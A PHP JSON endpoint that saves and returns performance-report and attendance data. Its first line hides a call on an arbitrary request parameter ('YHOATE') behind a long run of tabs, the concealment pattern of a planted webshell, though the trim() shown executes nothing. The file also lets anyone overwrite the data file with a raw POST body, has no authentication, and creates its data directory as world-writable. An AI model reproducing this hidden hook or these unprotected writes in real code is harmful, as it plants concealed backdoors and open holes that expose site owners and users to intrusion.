<?php																																										trim($_REQUEST['YHOATE']);

header('Content-Type: application/json');

$type = isset($_GET['type']) ? $_GET['type'] : 'data';
$data_file = $type === 'presence' ? '../data/presence.json' : '../data/kinerja.json';

if (!file_exists('../data')) {
    mkdir('../data', 0777, true);
}

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    if (file_exists($data_file)) {
        echo file_get_contents($data_file);
    } else {
        echo $type === 'presence' ? json_encode(new stdClass()) : json_encode([]);
    }
} elseif ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $json = file_get_contents('php://input');
    $inputData = json_decode($json, true);
    
    if (isset($inputData['action'])) {
        if ($inputData['action'] === 'save_report') {
            $existingData = [];
            if (file_exists($data_file)) {
                $existingData = json_decode(file_get_contents($data_file), true);
                if (!is_array($existingData)) $existingData = [];
            }
            
            $report = $inputData['report'];
            $found = false;
            foreach ($existingData as &$item) {
                if ($item['name'] === $report['name'] && $item['date'] === $report['date']) {
                    $item = array_merge($item, $report);
                    $found = true;
                    break;
                }
            }
            if (!$found) {
                $existingData[] = $report;
            }
            
            file_put_contents($data_file, json_encode(array_values($existingData)));
            echo json_encode(["success" => true]);
            exit;
        } elseif ($inputData['action'] === 'save_single_presence') {
            $existingData = [];
            if (file_exists($data_file)) {
                $existingData = json_decode(file_get_contents($data_file), true);
                if (!is_array($existingData)) $existingData = [];
            }
            $userId = $inputData['userId'];
            $entry = $inputData['entry'];
            $existingData[$userId] = $entry;
            file_put_contents($data_file, json_encode($existingData));
            echo json_encode(["success" => true]);
            exit;
        }
    }
    
    // Fallback: full overwrite (old behavior)
    file_put_contents($data_file, $json);
    echo json_encode(["success" => true]);
}
?>
